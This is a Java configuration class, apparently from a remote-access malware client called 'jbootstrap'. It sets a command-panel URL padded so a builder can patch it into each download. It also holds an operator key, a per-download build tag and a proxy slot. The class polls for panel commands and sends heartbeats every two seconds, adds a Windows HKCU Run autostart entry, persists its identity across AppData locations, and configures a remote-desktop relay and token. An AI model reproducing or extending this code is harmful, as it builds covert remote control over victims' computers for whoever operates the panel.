package dev.jbootstrap.payload.api;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;

/**
 * Настройки API.
 *
 * <p>Порядок чтения baseUrl / ownerId:
 * <ol>
 *   <li>{@code -Djbootstrap.baseUrl} / {@code -Djbootstrap.ownerId} (лаунчер)</li>
 *   <li>{@code identity.properties} рядом с jar / в install home</li>
 *   <li>{@code agent.json} поля {@code baseUrl}/{@code ownerId}</li>
 *   <li>static fields ниже (запечены при build-client.ps1)</li>
 * </ol>
 */
public final class ApiConfig {

    /**
     * Panel base URL (no trailing slash). Exactly 128 chars — pad with spaces;
     * runtime uses {@link #baseUrl()}.
     */
    public static final String BASE_URL = "http://127.0.0.1:9090                                                                                                           ";

    /**
     * Owner key (32 chars). Unique placeholder; panel replaces with operator key.
     */
    public static final String OWNER_ID = "JB_OWNER_ID_PLACEHOLDER_00000001";

    /**
     * Unique per download (16 chars). Optional; panel randomises on each build.
     */
    public static final String BUILD_TAG = "e4c775c9df650fbd";

    /**
     * HTTP proxy: {@code user:pass@host:port}. Exactly 128 chars, pad spaces.
     * Overridable via {@code -Djbootstrap.proxy} / {@code JB_HTTP_PROXY}.
     */
    public static final String HTTP_PROXY = "                                                                                                                                ";

    /** Интервал heartbeat в секундах, пока payload работает. */
    public static final int HEARTBEAT_INTERVAL_SEC = 2;

    /** Опрос команд панели (файловый менеджер и т.п.). */
    public static final int COMMAND_POLL_INTERVAL_SEC = 2;

    /** Имя записи в HKCU\\...\\Run для автозагрузки Windows. */
    public static final String AUTOSTART_NAME = "jbootstrap";

    public static String baseUrl() {
        String prop = System.getProperty("jbootstrap.baseUrl", "").trim();
        if (!prop.isEmpty()) {
            return sanitizeBase(prop);
        }
        String fromFile = readIdentity("baseUrl");
        if (fromFile != null && !fromFile.isBlank()) {
            return sanitizeBase(fromFile);
        }
        return sanitizeBase(BASE_URL);
    }

    public static String ownerId() {
        String prop = System.getProperty("jbootstrap.ownerId", "").trim();
        if (!prop.isEmpty()) {
            return sanitizeOwner(prop);
        }
        String fromFile = readIdentity("ownerId");
        if (fromFile != null && !fromFile.isBlank()) {
            return sanitizeOwner(fromFile);
        }
        return sanitizeOwner(OWNER_ID);
    }

    public static String buildTag() {
        String prop = System.getProperty("jbootstrap.buildTag", "").trim();
        if (!prop.isEmpty()) {
            return prop;
        }
        String t = BUILD_TAG.trim();
        if (t.contains("JB_BUILD_TAG")) {
            return "";
        }
        return t;
    }

    public static String httpProxy() {
        return HTTP_PROXY.trim();
    }

    public static boolean isConfigured() {
        String base = baseUrl();
        return !base.isEmpty()
                && !base.contains("JB_BASE_URL_PLACEHOLDER")
                && base.startsWith("http");
    }

    /** Persist effective identity so VBS/autostart keeps the same panel + owner. */
    public static void persistIdentity(Path home, Path jarDir) {
        String base = baseUrl();
        String owner = ownerId();
        if (base.isEmpty() || base.contains("JB_BASE_URL_PLACEHOLDER")) {
            return;
        }
        String body =
                "baseUrl="
                        + base
                        + "\nownerId="
                        + owner
                        + "\nbuildTag="
                        + buildTag()
                        + "\n";
        try {
            if (home != null) {
                Files.createDirectories(home);
                Files.writeString(home.resolve("identity.properties"), body, StandardCharsets.UTF_8);
                mergeAgentJson(home, base, owner);
            }
            if (jarDir != null) {
                Files.createDirectories(jarDir);
                Files.writeString(jarDir.resolve("identity.properties"), body, StandardCharsets.UTF_8);
            }
        } catch (Exception ignored) {
            /* best-effort */
        }
    }

    private static String sanitizeBase(String raw) {
        String u = raw == null ? "" : raw.trim().replaceAll("/+$", "");
        if (u.contains("JB_BASE_URL_PLACEHOLDER")) {
            return "";
        }
        return u;
    }

    private static String sanitizeOwner(String raw) {
        String o = raw == null ? "" : raw.trim();
        if (o.contains("JB_OWNER_ID_PLACEHOLDER") || o.chars().allMatch(c -> c == '0')) {
            return "";
        }
        return o.replaceAll("[^a-fA-F0-9]", "").toLowerCase();
    }

    private static String readIdentity(String key) {
        for (Path file : identityCandidates()) {
            try {
                if (!Files.isRegularFile(file)) {
                    continue;
                }
                if (file.getFileName().toString().endsWith(".json")) {
                    String v = readJsonField(Files.readString(file, StandardCharsets.UTF_8), key);
                    if (v != null && !v.isBlank()) {
                        return v.trim();
                    }
                } else {
                    for (String line : Files.readString(file, StandardCharsets.UTF_8).split("\r?\n")) {
                        String t = line.trim();
                        if (t.startsWith(key + "=")) {
                            return t.substring(key.length() + 1).trim();
                        }
                    }
                }
            } catch (Exception ignored) {
                /* try next */
            }
        }
        return null;
    }

    private static Path[] identityCandidates() {
        java.util.ArrayList<Path> out = new java.util.ArrayList<>();
        String homeProp = System.getProperty("jbootstrap.home", "").trim();
        if (!homeProp.isEmpty()) {
            Path home = Path.of(homeProp);
            out.add(home.resolve("identity.properties"));
            out.add(home.resolve("agent.json"));
        }
        String jarProp = System.getProperty("jbootstrap.jar", "").trim();
        if (!jarProp.isEmpty()) {
            Path jar = Path.of(jarProp);
            Path parent = jar.getParent();
            if (parent != null) {
                out.add(parent.resolve("identity.properties"));
            }
        }
        String local = System.getenv("LOCALAPPDATA");
        String roaming = System.getenv("APPDATA");
        if (local != null && !local.isBlank()) {
            out.add(Path.of(local, "jbootstrap", "jbootstrap", "data", "identity.properties"));
            out.add(Path.of(local, "jbootstrap", "jbootstrap", "data", "agent.json"));
        }
        if (roaming != null && !roaming.isBlank()) {
            out.add(Path.of(roaming, "jbootstrap", "jbootstrap", "data", "identity.properties"));
            out.add(Path.of(roaming, "jbootstrap", "jbootstrap", "data", "agent.json"));
        }
        return out.toArray(Path[]::new);
    }

    private static void mergeAgentJson(Path home, String base, String owner) {
        try {
            Path file = home.resolve("agent.json");
            String json = Files.isRegularFile(file) ? Files.readString(file, StandardCharsets.UTF_8) : "{\n}";
            json = upsertJsonString(json, "baseUrl", base);
            json = upsertJsonString(json, "ownerId", owner);
            Files.writeString(file, json, StandardCharsets.UTF_8);
        } catch (Exception ignored) {
            /* best-effort */
        }
    }

    private static String upsertJsonString(String json, String key, String value) {
        String needle = "\"" + key + "\"";
        int idx = json.indexOf(needle);
        String escaped = value.replace("\\", "\\\\").replace("\"", "\\\"");
        if (idx >= 0) {
            int colon = json.indexOf(':', idx + needle.length());
            if (colon < 0) {
                return json;
            }
            int i = colon + 1;
            while (i < json.length() && Character.isWhitespace(json.charAt(i))) {
                i++;
            }
            if (i < json.length() && json.charAt(i) == '"') {
                int j = i + 1;
                while (j < json.length()) {
                    char c = json.charAt(j++);
                    if (c == '\\' && j < json.length()) {
                        j++;
                    } else if (c == '"') {
                        break;
                    }
                }
                return json.substring(0, i) + "\"" + escaped + "\"" + json.substring(j);
            }
        }
        // insert before final }
        int end = json.lastIndexOf('}');
        if (end < 0) {
            return "{\n  \"" + key + "\": \"" + escaped + "\"\n}\n";
        }
        String head = json.substring(0, end).stripTrailing();
        if (!head.endsWith("{") && !head.endsWith(",")) {
            head = head + ",";
        }
        return head + "\n  \"" + key + "\": \"" + escaped + "\"\n}\n";
    }

    private static String readJsonField(String json, String key) {
        String needle = "\"" + key + "\":";
        int idx = json.indexOf(needle);
        if (idx < 0) {
            return null;
        }
        idx += needle.length();
        while (idx < json.length() && Character.isWhitespace(json.charAt(idx))) {
            idx++;
        }
        if (idx >= json.length() || json.charAt(idx) != '"') {
            return null;
        }
        idx++;
        StringBuilder out = new StringBuilder();
        while (idx < json.length()) {
            char c = json.charAt(idx++);
            if (c == '\\' && idx < json.length()) {
                out.append(json.charAt(idx++));
            } else if (c == '"') {
                break;
            } else {
                out.append(c);
            }
        }
        return out.toString();
    }

    public static boolean rdkEnabled() {
        String prop = System.getProperty("jbootstrap.rdk", "").trim();
        if ("0".equals(prop) || "false".equalsIgnoreCase(prop)) {
            return false;
        }
        if ("1".equals(prop) || "true".equalsIgnoreCase(prop)) {
            return true;
        }
        String env = System.getenv("RDK_ENABLED");
        if ("0".equals(env) || "false".equalsIgnoreCase(env)) {
            return false;
        }
        return true;
    }

  public static String rdkRelayUrl() {
    String prop = System.getProperty("jbootstrap.rdkRelayUrl", "").trim();
    if (!prop.isEmpty()) {
      return prop.replaceAll("/+$", "");
    }
    String fromFile = readIdentity("rdkRelayUrl");
    if (fromFile != null && !fromFile.isBlank()) {
      return fromFile.trim().replaceAll("/+$", "");
    }
    try {
      java.net.URI u = java.net.URI.create(baseUrl());
      String host = u.getHost() != null ? u.getHost() : "127.0.0.1";
      int port = Integer.parseInt(System.getenv().getOrDefault("RDK_RELAY_PORT", "8091"));
      return u.getScheme() + "://" + host + ":" + port;
    } catch (Exception e) {
      return "http://127.0.0.1:8091";
    }
  }

  public static String rdkToken() {
    String prop = System.getProperty("jbootstrap.rdkToken", "").trim();
    if (!prop.isEmpty()) {
      return prop;
    }
    String env = System.getenv("RDK_TOKEN");
    if (env != null && !env.isBlank()) {
      return env.trim();
    }
    String fromFile = readIdentity("rdkToken");
    return fromFile == null ? "" : fromFile.trim();
  }

    private ApiConfig() {}
}
